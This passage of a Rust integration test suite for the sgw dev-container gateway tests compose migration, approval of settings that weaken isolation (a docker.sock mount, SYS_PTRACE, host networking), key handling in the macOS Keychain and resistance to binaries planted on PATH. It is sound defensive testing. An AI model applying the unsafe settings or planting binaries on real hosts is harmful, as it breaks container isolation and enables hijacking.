            .contains("example | Dev")
    );
    let (code, _, stderr) = migrate(&f, &dir, &["update", "--apply", "--offline"], &[]);
    assert_eq!(code, Some(1), "{stderr}");
    assert!(
        stderr.contains(".devcontainer/devcontainer.json"),
        "{stderr}"
    );
    assert!(std::fs::read_to_string(&dcj).unwrap().contains("&& make"));
}

/// A project whose sgw.toml is from before #740 (one top-level version): the migration writes the
/// pinned shape, and the update after it goes through.
#[test]
fn migrate_on_a_project_from_before_the_pin() {
    let f = fixture();
    let dir = f._tmp.path().join("mig-legacy");
    assert!(sgw(&f, &["init", dir.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    legacy_toml(&dir, env!("CARGO_PKG_VERSION"));
    let df = dir.join(".devcontainer/Dockerfile");
    let text = std::fs::read_to_string(&df).unwrap();
    std::fs::write(&df, format!("{text}RUN echo mine\n")).unwrap();
    let (code, stdout, stderr) = migrate(
        &f,
        &dir,
        &["update", "--migrate", "--apply"],
        &[("FAKE_COMPOSE_JSON", COMPOSE_JSON)],
    );
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    let toml = std::fs::read_to_string(dir.join("sgw.toml")).unwrap();
    assert!(toml.contains("[sekimore]\nversion = "), "{toml}");
    let (code, stdout, stderr) = migrate(&f, &dir, &["update", "--apply", "--offline"], &[]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    let (_, stdout, _) = migrate(&f, &dir, &["update", "--offline"], &[]);
    assert!(stdout.contains("Everything is up to date."), "{stdout}");
}

/// #840: dev's environment changed in docker-compose.yml (a variable added, one changed, one
/// removed) moves variable by variable, never as `environment: !override`, which would drop
/// the relay file's SEKIMORE_* variables. The removal is listed and comes back; the real
/// Compose agrees with the rest, and the stack keeps every SEKIMORE_* variable.
#[test]
fn migrate_moves_dev_s_environment_by_variable_and_keeps_the_relay_file_s() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    init_here(&f);
    edit_compose(
        &f,
        "      - NODE_OPTIONS=--max-old-space-size=4096\n",
        "      - NODE_OPTIONS=--max-old-space-size=8192\n      - NEW=1\n",
    );
    edit_compose(&f, "      - PNPM_STORE_DIR=/pnpm-store\n", "");
    let dc = f.project.join(".devcontainer");
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--migrate"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    for want in [
        "      services.dev.environment.NODE_OPTIONS: changed — moved",
        "      services.dev.environment.NEW: added — moved",
        "      services.dev.environment.PNPM_STORE_DIR: removed — NOT moved: the local file can only add; it comes back with sgw's file",
        "  .devcontainer/compose.local.yml: ",
    ] {
        assert!(stdout.contains(want), "missing {want:?} in {stdout}");
    }
    assert!(!stdout.contains("stays an edit"), "{stdout}");
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--migrate", "--apply"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains(
            "docker compose config: the settings are the same with the moved files, but for \
             services.dev.environment.PNPM_STORE_DIR, listed above as NOT moved"
        ),
        "{stdout}"
    );
    let local = std::fs::read_to_string(dc.join("compose.local.yml")).unwrap();
    assert!(!local.contains("!override"), "{local}");
    assert!(
        local.contains("    - NODE_OPTIONS=--max-old-space-size=8192\n    - NEW=1\n"),
        "{local}"
    );
    // the stack as Compose reads it now: the project's variables, sgw's back, the relay file's
    let out = Command::new(&docker)
        .args(["compose", "--project-directory"])
        .arg(&dc)
        .args(["-p", "sgw-migrate-env"])
        .args(["-f", "docker-compose.yml", "-f", "docker-compose.relay.yml"])
        .args(["-f", "compose.local.yml", "config", "--format", "json"])
        .current_dir(&dc)
        .output()
        .unwrap();
    assert!(out.status.success(), "{}", text(&out).1);
    let v: serde_json::Value = serde_json::from_slice(&out.stdout).unwrap();
    let env = &v["services"]["dev"]["environment"];
    assert_eq!(env["NEW"], "1", "{env}");
    assert_eq!(env["NODE_OPTIONS"], "--max-old-space-size=8192", "{env}");
    assert_eq!(env["PNPM_STORE_DIR"], "/pnpm-store", "{env}");
    for k in [
        "SEKIMORE_BOOTSTRAP",
        "SEKIMORE_ALLOW_AGENT_FORWARD",
        "SEKIMORE_ALLOW_CREDENTIAL_HELPER",
        "SEKIMORE_PROJECT",
        "SEKIMORE_SIGNING_KEY_COMMENT",
    ] {
        assert!(env.get(k).is_some(), "{k}: {env}");
    }
}

/// `docker compose config --format json` of the project's stack as it is now, by the real
/// Compose: sgw's two files and compose.local.yml.
fn real_config(docker: &Path, dc: &Path) -> serde_json::Value {
    let out = Command::new(docker)
        .args(["compose", "--project-directory"])
        .arg(dc)
        .args(["-p", "sgw-migrate-env"])
        .args(["-f", "docker-compose.yml", "-f", "docker-compose.relay.yml"])
        .args(["-f", "compose.local.yml", "config", "--format", "json"])
        .current_dir(dc)
        .output()
        .unwrap();
    assert!(out.status.success(), "{}", text(&out).1);
    serde_json::from_slice(&out.stdout).unwrap()
}

/// #840: dev's whole `environment` removed from docker-compose.yml is each of sgw's variables
/// removed, listed and not moved: never `environment: !reset`, which would drop the relay
/// file's SEKIMORE_* too and stop `--apply` on them.
#[test]
fn migrate_lists_a_whole_environment_removed_by_variable() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    init_here(&f);
    let vars = [
        "CLAUDE_CONFIG_DIR",
        "PNPM_HOME",
        "PNPM_STORE_DIR",
        "npm_config_store_dir",
        "NODE_OPTIONS",
    ];
    edit_compose(
        &f,
        "    environment:\n      - CLAUDE_CONFIG_DIR=/home/vscode/.claude\n      - PNPM_HOME=/pnpm-store\n      - PNPM_STORE_DIR=/pnpm-store\n      - npm_config_store_dir=/pnpm-store\n      - NODE_OPTIONS=--max-old-space-size=4096\n",
        "",
    );
    // and a change that is moved, so that compose.local.yml is written and compared
    edit_compose(&f, "    dns:\n      - 127.0.0.1\n", "");
    let dc = f.project.join(".devcontainer");
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--migrate"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    for v in vars {
        let want = format!("      services.dev.environment.{v}: removed — NOT moved");
        assert!(stdout.contains(&want), "missing {want:?} in {stdout}");
    }
    assert!(!stdout.contains("services.dev.environment: "), "{stdout}");
    assert!(!stdout.contains("stays an edit"), "{stdout}");
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--migrate", "--apply"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains(
            "docker compose config: the settings are the same with the moved files, but for "
        ),
        "{stdout}"
    );
    let local = std::fs::read_to_string(dc.join("compose.local.yml")).unwrap();
    assert!(!local.contains("environment"), "{local}");
    assert!(local.contains("dns: !reset"), "{local}");
    // sgw's variables come back with its file, and the relay file's are all there
    let v = real_config(&docker, &dc);
    let env = &v["services"]["dev"]["environment"];
    for k in vars.into_iter().chain([
        "SEKIMORE_BOOTSTRAP",
        "SEKIMORE_PROJECT",
        "SEKIMORE_SIGNING_KEY_COMMENT",
    ]) {
        assert!(env.get(k).is_some(), "{k}: {env}");
    }
}

/// #840: labels go by key like environment, and a compose.local.yml that has them as a map
/// keeps the map, its own label with the moved one.
#[test]
fn migrate_moves_labels_by_key_into_a_map_the_local_file_has() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    init_here(&f);
    edit_compose(
        &f,
        "    env_file:\n",
        "    labels:\n      - com.example.team=web\n    env_file:\n",
    );
    let dc = f.project.join(".devcontainer");
    std::fs::write(
        dc.join("compose.local.yml"),
        "services:\n  dev:\n    labels:\n      com.example.owner: me\n",
    )
    .unwrap();
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--migrate"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains("      services.dev.labels: added — moved"),
        "{stdout}"
    );
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--migrate", "--apply"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains("docker compose config: the settings are the same with the moved files"),
        "{stdout}"
    );
    let local = std::fs::read_to_string(dc.join("compose.local.yml")).unwrap();
    assert!(
        local.contains("    labels:\n      com.example.owner: me\n      com.example.team: web\n"),
        "{local}"
    );
    let v = real_config(&docker, &dc);
    let labels = &v["services"]["dev"]["labels"];
    assert_eq!(labels["com.example.owner"], "me", "{labels}");
    assert_eq!(labels["com.example.team"], "web", "{labels}");
}

/// #840: a compose.local.yml with dev's environment tagged (`!override`) would lose it to the
/// moved variables: `--apply` stops and writes nothing.
#[test]
fn migrate_stops_on_a_tagged_environment_in_the_local_file() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    init_here(&f);
    edit_compose(
        &f,
        "      - NODE_OPTIONS=--max-old-space-size=4096\n",
        "      - NODE_OPTIONS=--max-old-space-size=4096\n      - NEW=1\n",
    );
    let dc = f.project.join(".devcontainer");
    let local = "services:\n  dev:\n    environment: !override\n      - MINE=1\n";
    std::fs::write(dc.join("compose.local.yml"), local).unwrap();
    let compose = std::fs::read_to_string(dc.join("docker-compose.yml")).unwrap();
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--migrate", "--apply"]);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains(
            ".devcontainer/compose.local.yml: services.dev.environment is written there with a tag"
        ),
        "{stderr}"
    );
    assert_eq!(
        std::fs::read_to_string(dc.join("compose.local.yml")).unwrap(),
        local
    );
    assert_eq!(
        std::fs::read_to_string(dc.join("docker-compose.yml")).unwrap(),
        compose
    );
}

// ---- #741: compose settings that weaken isolation -------------------------------------------

/// Real `docker compose config --format json` (Compose 5.8.1) of an `sgw init` project:
/// sgw's own files, and with a compose.local.yml that weakens isolation (paths rewritten to
/// /home/user/proj). relay/src/host/approvals.rs's tests say which settings each holds.
fn compose_fixture(name: &str) -> String {
    std::fs::read_to_string(
        Path::new(env!("CARGO_MANIFEST_DIR"))
            .join("tests/fixtures/compose")
            .join(name),
    )
    .unwrap()
}

/// `sgw <args>` against a stack whose compose is `merged` and sgw's own files the baseline.
fn unsafe_cmd(f: &Fixture, args: &[&str], merged: &str) -> Command {
    let mut c = sgw(f, args);
    c.env("FAKE_BASELINE_JSON", compose_fixture("baseline.json"))
        .env("FAKE_COMPOSE_JSON", compose_fixture(merged))
        // the sidecar the baseline declares gets a container of its own when recreated
        .env("FAKE_PER_SERVICE", "1")
        .env("USER", "alice");
    c
}

/// The hash (24 digits) after `--approve` in what sgw said.
fn approve_hash(said: &str) -> String {
    let at = said.find("--approve ").expect(said) + "--approve ".len();
    said[at..]
        .split_whitespace()
        .next()
        .unwrap_or_default()
        .to_string()
}

/// The one-shot container's argv, as the fake logged it, for `approvals <sub>`.
fn oneshot_line(log: &str, sub: &str) -> Option<String> {
    log.lines()
        .find(|l| l.starts_with("run --rm") && l.contains(&format!(" approvals {sub} ")))
        .map(str::to_string)
}

fn hex_of(bytes: &[u8]) -> String {
    bytes.iter().map(|b| format!("{b:02x}")).collect()
}

/// The whole hash an `approvals add` was given.
fn added_hash(log: &str) -> String {
    let add = oneshot_line(log, "add").expect(log);
    add.split(" --hash ").nth(1).unwrap()[..64].to_string()
}

/// The hash of `merged`'s unsafe settings, approved in `f` (recorded through `--approve`, and
/// kept by the fake's database for the runs after); the log starts again afterwards.
fn approved_hash(f: &Fixture, merged: &str) -> String {
    let out = unsafe_cmd(f, &["recreate", "--no-unlock"], merged)
        .output()
        .unwrap();
    let h = approve_hash(&text(&out).1);
    let out = unsafe_cmd(f, &["recreate", "--no-unlock", "--approve", &h], merged)
        .output()
        .unwrap();
    assert!(out.status.success(), "{}", text(&out).1);
    let full = added_hash(&log(f));
    fresh_log(f);
    full
}

/// The fake's log and what it keeps of the runs so far started again, but the approvals.
fn fresh_log(f: &Fixture) {
    std::fs::write(&f.log, "").unwrap();
    for kept in ["acted", "gen"] {
        let _ = std::fs::remove_file(format!("{}.{kept}", f.log.display()));
    }
}

#[test]
fn recreate_with_unsafe_settings_and_no_terminal_refuses_and_says_how_to_approve() {
    let f = fixture();
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "unsafe-a.json")
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    for l in [
        "Compose settings that weaken isolation, against sgw's own files (",
        "  - sekimore-gw ports {\"host_ip\":\"127.0.0.1\",\"mode\":\"ingress\",\"protocol\":\"tcp\",\"published\":\"8080\",\"target\":8080}\n  + sekimore-gw ports {\"mode\":\"ingress\",\"protocol\":\"tcp\",\"published\":\"8090\",\"target\":8080}\n",
        "  + dev volumes /var/run/docker.sock:/var/run/docker.sock:rw\n",
        "  + sekimore-gw environment SEKIMORE_DB_PATH=/elsewhere/db\n",
        "Nothing was done. Approve them with: sgw recreate --no-unlock --approve ",
    ] {
        assert!(stderr.contains(l), "{l}: {stderr}");
    }
    assert!(!stdout.contains("+ "), "the diff goes to stderr: {stdout}");
    let log = log(&f);
    assert!(!log.contains(" up -d"), "{log}");
    assert!(!log.lines().any(|l| l.starts_with("pull ")), "{log}");
    // the approvals were read from the baseline's volume, by the baseline's image, pulled; and
    // nothing was recorded
    assert_eq!(
        oneshot_line(&log, "list").expect(&log),
        "run --rm --pull never --network none --entrypoint sekimore-relay \
         -v gateway-data-sgw-sample:/data ghcr.io/amakata/sekimore-gw@sha256:feed \
         approvals list --json --db /data/security_gateway.db"
    );
    assert!(oneshot_line(&log, "add").is_none(), "{log}");
    // what was seen is written for the Web UI, with the settings on stdin
    let observe = oneshot_line(&log, "observe").expect(&log);
    assert!(
        observe.starts_with("run --rm -i --pull never --network none ")
            && observe.contains(" approvals observe --project proj --hash "),
        "{observe}"
    );
    assert!(
        log.contains("STDIN: [\"+ ") && log.contains("\"+ tool network_mode host\""),
        "{log}"
    );
}

/// #799: with no `USER`, the approver is the password database's name for this user, never what
/// an `id` earlier on PATH says.
#[test]
fn the_approver_without_user_is_never_asked_of_an_id_on_path() {
    let f = fixture();
    let marker = f._tmp.path().join("planted.log");
    let home_bin = f._tmp.path().join("home/.local/bin");
    planted(&home_bin, "id", &marker);
    let path = format!(
        "{}:{}:{}",
        home_bin.display(),
        f.bin.display(),
        std::env::var("PATH").unwrap_or_default()
    );
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "unsafe-a.json")
        .output()
        .unwrap();
    let h = approve_hash(&text(&out).1);
    let out = unsafe_cmd(
        &f,
        &["recreate", "--no-unlock", "--approve", &h],
        "unsafe-a.json",
    )
    .env_remove("USER")
    .env("PATH", &path)
    .output()
    .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(
        !marker.exists(),
        "{}",
        std::fs::read_to_string(&marker).unwrap()
    );
    let me = Command::new("/usr/bin/id").arg("-un").output().unwrap();
    let me = String::from_utf8_lossy(&me.stdout).trim().to_string();
    let log = log(&f);
    let add = oneshot_line(&log, "add").expect(&log);
    assert!(add.contains(&format!(" --by {me} ")), "{add}");
}

/// #799: `sgw open` runs vscode.sh with the system's bash and PATH: a bash, ps or grep earlier
/// on PATH is never run, and VS Code (the `code` CLI named on the host) gets the operator's PATH
/// back. Linux only: on a Mac this would touch launchd and the real VS Code.
#[cfg(not(target_os = "macos"))]
#[test]
fn open_runs_the_script_with_the_system_s_programs_and_gives_vs_code_your_path() {
    let f = fixture();
    let marker = f._tmp.path().join("planted.log");
    let home_bin = f._tmp.path().join("home/.local/bin");
    for name in [
        "bash", "ps", "grep", "sed", "awk", "uname", "tr", "cut", "env", "seq", "sleep", "code",
    ] {
        planted(&home_bin, name, &marker);
    }
    let path = format!(
        "{}:{}:{}",
        home_bin.display(),
        f.bin.display(),
        std::env::var("PATH").unwrap_or_default()
    );
    let open = |args: &[&str], code: Option<&Path>| {
        let mut c = sgw(&f, args);
        c.env("PATH", &path)
            .env("HOME", f._tmp.path().join("home"))
            .env_remove("TERM_PROGRAM")
            .env_remove("SEKIMORE_VSCODE_CODE")
            .env("SGW_TEST_VSCODE_CANDIDATES", f._tmp.path().join("no-code"));
        if let Some(code) = code {
            c.env("SEKIMORE_VSCODE_CODE", code);
        }
        c.output().unwrap()
    };

    let out = open(&["open", "--check"], None);
    let (stdout, stderr) = text(&out);
    assert!(stdout.contains("VS Code:"), "{stdout}{stderr}");
    assert!(
        !marker.exists(),
        "{}",
        std::fs::read_to_string(&marker).unwrap()
    );

    // with no trusted `code`, launching says how to name one
    let out = open(&["open"], None);
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(2), "{stdout}{stderr}");
    assert!(stderr.contains("SEKIMORE_VSCODE_CODE"), "{stderr}");

    // launched: the fake `code` leaves a process ps sees as VS Code, and logs its PATH
    let seen = f._tmp.path().join("code.log");
    let code = f._tmp.path().join("vscode/bin/code");
    std::fs::create_dir_all(code.parent().unwrap()).unwrap();
    write_executable(
        &code,
        format!(
            "#!/bin/bash\nprintf '%s\\n' \"$PATH\" > '{}'\n(exec -a code /bin/sleep 5) &\n",
            seen.display()
        )
        .as_bytes(),
    );
    let out = open(&["open"], Some(&code));
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert_eq!(
        std::fs::read_to_string(&seen).unwrap().trim(),
        path,
        "VS Code gets your PATH"
    );
    assert!(
        !marker.exists(),
        "{}",
        std::fs::read_to_string(&marker).unwrap()
    );
}

#[test]
fn approve_records_the_settings_and_goes_on_and_the_next_run_asks_nothing() {
    let f = fixture();
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "unsafe-a.json")
        .output()
        .unwrap();
    let h = approve_hash(&text(&out).1);
    let out = unsafe_cmd(
        &f,
        &["recreate", "--no-unlock", "--approve", &h],
        "unsafe-a.json",
    )
    .output()
    .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains(&format!(
            "Approved ({}); recorded in the gateway's data volume.",
            &h[..12]
        )),
        "{stdout}"
    );
    assert!(
        stdout.contains("  + sekimore-gw cap_add \"SYS_PTRACE\""),
        "{stdout}"
    );
    let log = log(&f);
    let add = oneshot_line(&log, "add").expect(&log);
    assert!(
        add.starts_with(
            "run --rm -i --pull never --network none --entrypoint sekimore-relay \
             -v gateway-data-sgw-sample:/data ghcr.io/amakata/sekimore-gw@sha256:feed \
             approvals add --hash "
        ),
        "{add}"
    );
    assert!(
        add.ends_with(
            " --by alice --project proj --audit /data/relay/audit.jsonl \
             --db /data/security_gateway.db"
        ),
        "{add}"
    );
    // signed by the host: 64 hex digits, from a key of the host's own (0600, outside the project)
    let mac = add
        .split(" --mac ")
        .nth(1)
        .unwrap()
        .split(' ')
        .next()
        .unwrap();
    assert_eq!(mac.len(), 64, "{add}");
    let key = f._tmp.path().join("host-config/sgw/approvals.key");
    {
        use std::os::unix::fs::PermissionsExt;
        let meta = std::fs::metadata(&key).unwrap();
        assert_eq!(meta.permissions().mode() & 0o777, 0o600);
        assert_eq!(meta.len(), 32);
    }
    assert!(
        !log.contains(&hex_of(&std::fs::read(&key).unwrap())),
        "the key never leaves the host"
    );
    let full = added_hash(&log);
    assert!(full.starts_with(&h));
    // the settings on stdin, as a JSON list
    let stdin = log
        .lines()
        .skip_while(|l| !l.contains(" approvals add "))
        .find(|l| l.starts_with("STDIN: "))
        .unwrap();
    let settings: Vec<String> = serde_json::from_str(&stdin["STDIN: ".len()..]).unwrap();
    assert!(settings.contains(
        &"+ sekimore-gw ports {\"mode\":\"ingress\",\"protocol\":\"tcp\",\"published\":\"8090\",\"target\":8080}"
            .to_string()
    ));
    // the approval, then the recreate
    let at_add = log.find(" approvals add ").unwrap();
    let at_up = log.find(" up -d --force-recreate").expect(&log);
    assert!(at_add < at_up, "{log}");

    // approved already: no question, no --approve
    fresh_log(&f);
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "unsafe-a.json")
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains(&format!(
            "Compose settings that weaken isolation: approved ({}).",
            &h[..12]
        )),
        "{stdout}"
    );
    assert!(!stdout.contains("+ sekimore-gw"), "{stdout}");
    assert!(!stderr.contains("Approve them"), "{stderr}");
    assert!(oneshot_line(&crate::log(&f), "add").is_none());
}

/// #768: a fake `security` on the fixture's PATH, its key item in `keychain.item`, every argv
/// (and what came down `-i`'s stdin, marked) in `security.log`. FAKE_KEYCHAIN_LOCKED: a locked
/// Keychain that cannot ask (an SSH session); FAKE_KEYCHAIN_LOCKED_ONCE (a file): locked for the
/// first run of `security` only, the file left as the mark that it was. The words and exits are from memory of macOS's
/// `security`, not taken off a Mac: 44 for no item, 36 for no way to ask. #818: the records'
/// counts (`sekimore-gw-records`, one item a project) in `keychain.records/<account>`, replaced
/// by `add-generic-password -U`; FAKE_KEYCHAIN_DROPS_SEQ: an add of a count that keeps nothing;
/// FAKE_RECORDS_SWAP=`<n>|<from>|<to>|<value>`: at the n-th read of a count, before it answers,
/// another sgw's save (the file `from` copied to `to`, the count set to `value`).
#[cfg(feature = "test-hooks")]
fn keychain(f: &Fixture) -> (PathBuf, PathBuf) {
    let item = f._tmp.path().join("keychain.item");
    let log = f._tmp.path().join("security.log");
    let records = f._tmp.path().join("keychain.records");
    let script = format!(
        r#"#!/usr/bin/env bash
printf 'ARGV: %s\n' "$*" >> "{log}"
if [ -n "${{FAKE_KEYCHAIN_LOCKED:-}}" ]; then
  echo "security: SecKeychainSearchCopyNext: User interaction is not allowed." >&2; exit 36
fi
if [ -n "${{FAKE_KEYCHAIN_LOCKED_ONCE:-}}" ] && [ ! -e "$FAKE_KEYCHAIN_LOCKED_ONCE" ]; then
  : > "$FAKE_KEYCHAIN_LOCKED_ONCE"
  echo "security: SecKeychainSearchCopyNext: User interaction is not allowed." >&2; exit 36
fi
not_found() {{
  echo "security: SecKeychainSearchCopyNext: The specified item could not be found in the keychain." >&2
  exit 44
}}
case "$1" in
  find-generic-password)
    if [ "$*" = "find-generic-password -s sekimore-gw-approvals -a approvals-key -w login.keychain" ]; then
      if [ -f "{item}" ]; then cat "{item}"; echo; exit 0; fi
      not_found
    fi
    [ "$2 $3 $4 $6 $7 $#" = "-s sekimore-gw-records -a -w login.keychain 7" ] || exit 99
    case "$5" in *[!0-9a-f]*|"") exit 99 ;; esac
    n=$(( $(cat "{records}.reads" 2>/dev/null || echo 0) + 1 )); echo "$n" > "{records}.reads"
    if [ -n "${{FAKE_RECORDS_SWAP:-}}" ]; then
      IFS='|' read -r at from to value <<< "$FAKE_RECORDS_SWAP"
      if [ "$n" = "$at" ]; then cp "$from" "$to"; printf '%s' "$value" > "{records}/$5"; fi
    fi
    if [ -f "{records}/$5" ]; then cat "{records}/$5"; echo; exit 0; fi
    not_found ;;
  -i)
    while read -r cmd rest; do
      printf 'STDIN: %s %s\n' "$cmd" "${{rest//-w [0-9a-f]*/-w ***}}" >> "{log}"
      printf 'security> '
      set -- $rest
      # only /usr/bin/security is trusted (-T), and the login keychain is named
      if [ "$cmd $1 $2 $3 $4 $5 $6 $7 $9 $#" = "add-generic-password -s sekimore-gw-approvals -a approvals-key -T /usr/bin/security -w login.keychain 9" ]; then
        if [ -f "{item}" ]; then
          echo "security: SecKeychainItemCreateFromContent (<default>): The specified item already exists in the keychain." >&2
        else
          printf '%s' "$8" > "{item}"
        fi
      elif [ "$cmd $1 $2 $3 $4 $6 $7 $8 ${{10}} $#" = "add-generic-password -U -s sekimore-gw-records -a -T /usr/bin/security -w login.keychain 10" ]; then
        case "$5" in *[!0-9a-f]*|"") exit 99 ;; esac
        mkdir -p "{records}"
        [ -n "${{FAKE_KEYCHAIN_DROPS_SEQ:-}}" ] || printf '%s' "$9" > "{records}/$5"
      else
        exit 99
      fi
    done
    exit 0 ;;
esac
exit 99
"#,
        item = item.display(),
        log = log.display(),
        records = records.display(),
    );
    write_executable(&f.bin.join("security"), script.as_bytes());
    (item, log)
}

#[cfg(feature = "test-hooks")]
fn in_keychain(c: &mut Command) -> &mut Command {
    c.env("SGW_TEST_KEYSTORE", "keychain")
}

/// #768: on macOS the approval is signed with a key in the Keychain: no file, never in argv,
/// and the next run finds the approval.
#[cfg(feature = "test-hooks")]
#[test]
fn on_macos_the_key_is_in_the_keychain_and_the_approval_holds() {
    let f = fixture();
    let (item, slog) = keychain(&f);
    let out = in_keychain(&mut unsafe_cmd(
        &f,
        &["recreate", "--no-unlock"],
        "unsafe-a.json",
    ))
    .output()
    .unwrap();
    let h = approve_hash(&text(&out).1);
    let out = in_keychain(&mut unsafe_cmd(
        &f,
        &["recreate", "--no-unlock", "--approve", &h],
        "unsafe-a.json",
    ))
    .output()
    .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(stdout.contains("Approved ("), "{stdout}");
    let key_file = f._tmp.path().join("host-config/sgw/approvals.key");
    assert!(!key_file.exists(), "no key file on macOS");
    let held = std::fs::read_to_string(&item).unwrap();
    assert_eq!(held.len(), 64, "{held}");
    let calls = std::fs::read_to_string(&slog).unwrap();
    assert!(
        calls
            .lines()
            .filter(|l| l.starts_with("ARGV: "))
            .all(|l| !l.contains(&held)),
        "the key only ever goes down stdin: {calls}"
    );
    assert!(!log(&f).contains(&held), "the key never leaves the host");
    assert!(!stderr.contains("Keychain"), "{stderr}");

    fresh_log(&f);
    let out = in_keychain(&mut unsafe_cmd(
        &f,
        &["recreate", "--no-unlock"],
        "unsafe-a.json",
    ))
    .output()
    .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains(&format!(
            "Compose settings that weaken isolation: approved ({}).",
            &h[..12]
        )),
        "{stdout}"
    );
    assert!(!key_file.exists());
}

/// #768: a key file at the old path is never used on macOS (dev can write the home, and could
/// have put it there): sgw says so once a run and leaves it; what it signed is asked once more,
/// and approved with a new key in the Keychain.
#[cfg(feature = "test-hooks")]
#[test]
fn a_key_file_on_macos_is_not_used_and_its_approvals_are_asked_again() {
    let f = fixture();
    let (item, _) = keychain(&f);
    // approved with the file, as before this version (or by dev)
    approved_hash(&f, "unsafe-a.json");
    let key_file = f._tmp.path().join("host-config/sgw/approvals.key");
    let old = std::fs::read(&key_file).unwrap();
    let unused = format!(
        "{} is not used: on macOS sgw keeps its approvals key in the Keychain, and a file there may be anyone's (dev can write your home). It may be deleted",
        key_file.display()
    );

    let out = in_keychain(&mut unsafe_cmd(
        &f,
        &["recreate", "--no-unlock"],
        "unsafe-a.json",
    ))
    .output()
    .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert_eq!(stderr.matches(&unused).count(), 1, "{stderr}");
    assert!(
        stderr.contains("Nothing was done. Approve them with: sgw recreate --no-unlock --approve "),
        "{stderr}"
    );
    assert!(!log(&f).contains(" up -d"));
    // left as it was; the Keychain holds a key of its own
    assert_eq!(std::fs::read(&key_file).unwrap(), old);
    let held = std::fs::read_to_string(&item).unwrap();
    assert_eq!(held.len(), 64);
    assert_ne!(held, hex_of(&old));

    // approved once more, with the Keychain's key: holds at the next run
    let h = approve_hash(&stderr);
    fresh_log(&f);
    let out = in_keychain(&mut unsafe_cmd(
        &f,
        &["recreate", "--no-unlock", "--approve", &h],
        "unsafe-a.json",
    ))
    .output()
    .unwrap();
    assert_eq!(out.status.code(), Some(0), "{}", text(&out).1);
    fresh_log(&f);
    let out = in_keychain(&mut unsafe_cmd(
        &f,
        &["recreate", "--no-unlock"],
        "unsafe-a.json",
    ))
    .output()
    .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(stdout.contains("approved ("), "{stdout}");
    assert_eq!(stderr.matches(&unused).count(), 1, "{stderr}");
    assert_eq!(std::fs::read_to_string(&item).unwrap(), held);
}

/// #768: a Keychain that does not answer (locked, an SSH session that cannot ask) stops the
/// command before anything runs, and the key is not put in a file instead.
#[cfg(feature = "test-hooks")]
#[test]
fn a_keychain_that_cannot_answer_stops_and_writes_no_file() {
    let f = fixture();
    keychain(&f);
    let key_file = f._tmp.path().join("host-config/sgw/approvals.key");
    for args in [
        &["recreate", "--no-unlock"][..],
        &[
            "recreate",
            "--no-unlock",
            "--approve",
            "0123456789abcdef01234567",
        ][..],
    ] {
        fresh_log(&f);
        let out = in_keychain(&mut unsafe_cmd(&f, args, "unsafe-a.json"))
            .env("FAKE_KEYCHAIN_LOCKED", "1")
            .output()
            .unwrap();
        let (stdout, stderr) = text(&out);
        assert_ne!(out.status.code(), Some(0), "{stdout}{stderr}");
        assert!(
            stderr.contains(
                "the macOS Keychain did not give sgw this host's approvals key (security: SecKeychainSearchCopyNext: User interaction is not allowed.)"
            ),
            "{stderr}"
        );
        assert!(
            stderr.contains("No key was put in a file instead"),
            "{stderr}"
        );
        let log = log(&f);
        assert!(!log.contains(" up -d"), "{log}");
        assert!(oneshot_line(&log, "add").is_none(), "{log}");
        assert!(!key_file.exists());
    }
}

/// #768: sgw's record of a project, checked with the key in the Keychain; a Keychain that cannot
/// answer is said as such, not as a record that does not hold or no record at all.
#[cfg(feature = "test-hooks")]
#[test]
fn a_record_the_keychain_cannot_check_is_said_as_such() {
    let f = fixture();
    keychain(&f);
    let dir = f._tmp.path().join("kc-proj");
    let out = in_keychain(&mut sgw(&f, &["init", dir.to_str().unwrap()]))
        .output()
        .unwrap();
    assert!(out.status.success(), "{}", text(&out).1);
    assert!(!f._tmp.path().join("host-config/sgw/approvals.key").exists());
    let check = |locked: bool| {
        let mut c = sgw(&f, &["check"]);
        in_keychain(&mut c).current_dir(&dir);
        if locked {
